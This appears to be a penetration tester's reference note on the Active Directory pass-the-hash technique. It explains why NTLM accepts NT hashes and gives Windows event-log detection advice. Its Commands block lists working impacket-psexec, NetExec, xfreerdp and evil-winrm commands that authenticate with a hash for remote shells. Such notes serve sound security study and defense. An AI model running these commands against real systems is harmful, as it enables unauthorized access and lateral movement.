---
note_id: AD-5-02
title: "Pass-the-hash"
type: technique
phase: lateral
mitre: [T1550.002]
impact_tier: standard
state_modifying: false
tools: [impacket, netexec, crackmapexec]
canvas_node_id: 4506c7b0694b
tags: [active-directory, technique, phase/lateral, mitre/T1550.002]
---

# Pass-the-hash

**MITRE:** `T1550.002`  |  **Phase:** `lateral`  |  **Tools:** `impacket`, `netexec`, `crackmapexec`
> **Detection:** 4624 type 3 with NTLMSSP and no matching interactive logon.

---

### Affected object / attribute
**NTLM authentication** — the NT hash is the credential.

### Concept (deep)
NTLM auth accepts the **NT hash** directly — no cracking needed. Works where NTLM is allowed; blocked by Kerberos-only or `RestrictNTLM`.

### Commands
```bash
# ── psexec PTH ──────────────────────────────────────────────────────
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:<nt> \
  corp.local/admin@10.10.10.5

# ── NetExec validate ────────────────────────────────────────────────
nxc smb 10.10.10.5 -u administrator -H <nt>

# ── RDP PTH ──────────────────────────────────────────────────────────
xfreerdp /v:10.10.10.5 /u:admin /pth:<nt> /cert-ignore

# ── WinRM PTH ────────────────────────────────────────────────────────
evil-winrm -i 10.10.10.5 -u admin -H <nt>
```

### Detection
**4624 type 3** with NTLMSSP for accounts that normally use Kerberos; **4776**; `RestrictNTLM` + Credential Guard.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[M4 - Tier-0 - Domain Admin]] *(NT hash)*
- **Downstream / Next Steps:** [[WMI - WinRM - SMB remote execution]] *(NTLM hash)*
- **Related Concepts:** [[Overpass-the-hash]], [[Pass-the-ticket]], [[WMI - WinRM - SMB remote execution]]
- **Tools Used:** [[impacket]], [[NetExec]], [[CrackMapExec]]
- **Visual Map:** [[AD.canvas]]
